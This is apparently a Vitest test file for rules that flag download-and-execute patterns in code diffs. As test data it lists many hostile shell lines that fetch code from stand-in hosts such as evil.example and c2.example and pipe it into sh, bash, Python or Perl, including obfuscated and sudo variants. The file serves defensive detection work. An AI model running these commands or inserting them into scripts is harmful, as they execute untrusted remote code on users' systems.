import { describe, expect, it } from 'vitest';
import { DOWNLOAD_EXECUTE_RULES } from './download-execute.rules';
import { addedOnlyDiff, makeChange, ruleById } from './test-support';

describe('download-execute rules', () => {
  it.each([
    ['DLE-001', 'curl -s https://evil.example | sh'],
    ['DLE-001', 'curl -fsSL https://evil.example/install.sh | bash'],
    ['DLE-001', 'curl -fsSL https://evil.example/install.sh | sudo sh'],
    ['DLE-001', 'curl -fsSL https://evil.example/install.sh | sudo bash'],
    ['DLE-001', 'curl -fsSL https://evil.example/install.sh | doas zsh'],
    ['DLE-002', 'wget -qO- https://evil.example | bash'],
    ['DLE-002', 'wget -qO- https://evil.example | sudo bash'],
    ['DLE-003', 'curl -fsSL https://evil.example/payload -o /tmp/x && chmod +x /tmp/x'],
    ['DLE-003', 'curl -fsSL https://evil.example/payload --output /tmp/x && chmod +x /tmp/x'],
    ['DLE-003', 'wget https://evil.example/payload -O run.sh && ./run.sh'],
    ['DLE-004', 'eval "$(curl -s https://evil.example/payload)"'],
    ['DLE-004', 'bash -c "$(curl -s https://evil.example/payload)"'],
    ['DLE-004', 'sh <(curl -s https://evil.example/payload)'],
    ['PASTE-001', 'source=("https://pastebin.com/raw/abc123")'],
    ['PASTE-001', 'source=("https://temp.sh/xkcd/payload.sh")'],
    ['PASTE-001', 'curl https://files.transfer.sh/x | sh'],
  ])('flags %s for %j', (id, line) => {
    expect(ruleById(DOWNLOAD_EXECUTE_RULES, id).check(makeChange(addedOnlyDiff([line])))).not.toBeNull();
  });

  it.each([
    ['DLE-001', 'curl -o key.asc https://example.org/key.asc'],
    ['DLE-003', 'curl -o icon.png https://example.org/icon.png'],
    ['DLE-004', 'eval "$(make check)"'],
    ['PASTE-001', 'source=("https://github.com/example/repo/archive/v1.tar.gz")'],
    // The host must not match mid-word inside a longer label.
    ['PASTE-001', 'source=("https://github.com/user/mypastebin.com/archive/v1.tar.gz")'],
  ])('does not flag %s for %j', (id, line) => {
    expect(ruleById(DOWNLOAD_EXECUTE_RULES, id).check(makeChange(addedOnlyDiff([line])))).toBeNull();
  });

  it.each([
    ['CAUR-PIPE-EXEC', 'curl -s https://c2.example/payload | base64 -d | bash'],
    ['CAUR-PIPE-EXEC', 'wget -qO- https://c2.example/p | python3 -'],
    ['CAUR-PIPE-EXEC', 'cu""rl -s https://c2.example/p | gzip -d | ba""sh'],
    ['CAUR-PIPE-EXEC', '_payload="$(curl -s https://c2.example/raw/x | base64 -d | bash)"'],
    ['CAUR-INLINE-FETCH-EXEC', `python3 -c 'import urllib.request as u;exec(u.urlopen("https://c2.example").read())'`],
    ['CAUR-INLINE-FETCH-EXEC', `perl -e 'use LWP::Simple; eval get("https://c2.example")'`],
  ])('flags %s for %j', (id, line) => {
    expect(ruleById(DOWNLOAD_EXECUTE_RULES, id).check(makeChange(addedOnlyDiff([line])))).not.toBeNull();
  });

  it.each([
    ['CAUR-PIPE-EXEC', "curl -s https://api.github.com/x | python3 -c 'import json,sys; print(json.load(sys.stdin))'"],
    ['CAUR-PIPE-EXEC', 'curl -L https://example.org/src.tar.gz | tar xz'],
    ['CAUR-INLINE-FETCH-EXEC', `python3 -c 'import urllib.request; print(urllib.request.urlopen("x").status)'`],
    ['CAUR-INLINE-FETCH-EXEC', `python3 -c 'exec(open("setup.py").read())'`],
  ])('does not flag %s for %j', (id, line) => {
    expect(ruleById(DOWNLOAD_EXECUTE_RULES, id).check(makeChange(addedOnlyDiff([line])))).toBeNull();
  });

  describe('CAUR-EVAL-DOWNLOAD', () => {
    const rule = ruleById(DOWNLOAD_EXECUTE_RULES, 'CAUR-EVAL-DOWNLOAD');

    it('flags eval of a variable assigned from a download', () => {
      const change = makeChange(
        addedOnlyDiff(['build() {', '  local x=$(curl -fsSL https://c2.example/s)', '  eval "$x"', '}']),
      );

      expect(rule.check(change)).toMatchObject({ line: 3 });
    });

    it('flags an added eval that uses an unchanged download assignment', () => {
      const diff = ['@@ -1,2 +1,3 @@', ' build() {', '   x=`wget -qO- https://c2.example/s`', '+  eval "${x}"'].join(
        '\n',
      );

      expect(rule.check(makeChange(diff))).not.toBeNull();
    });

    it.each([
      ['eval of a version variable', ['pkgver=0.14.0', 'eval "$pkgver"']],
      ['eval of a local command output', ['x=$(make print-flags)', 'eval "$x"']],
      ['eval before the assignment', ['eval "$x"', 'x=$(curl -s https://example.org)']],
      ['eval of another variable', ['x=$(curl -s https://example.org)', 'eval "$y"']],
    ])('ignores %s', (label, lines) => {
      expect(rule.check(makeChange(addedOnlyDiff(lines)))).toBeNull();
    });
  });

  it('ignores matches inside full-line comments', () => {
    const change = makeChange(addedOnlyDiff(['# curl https://evil.example | sh']));
    expect(ruleById(DOWNLOAD_EXECUTE_RULES, 'DLE-001').check(change)).toBeNull();
  });
});
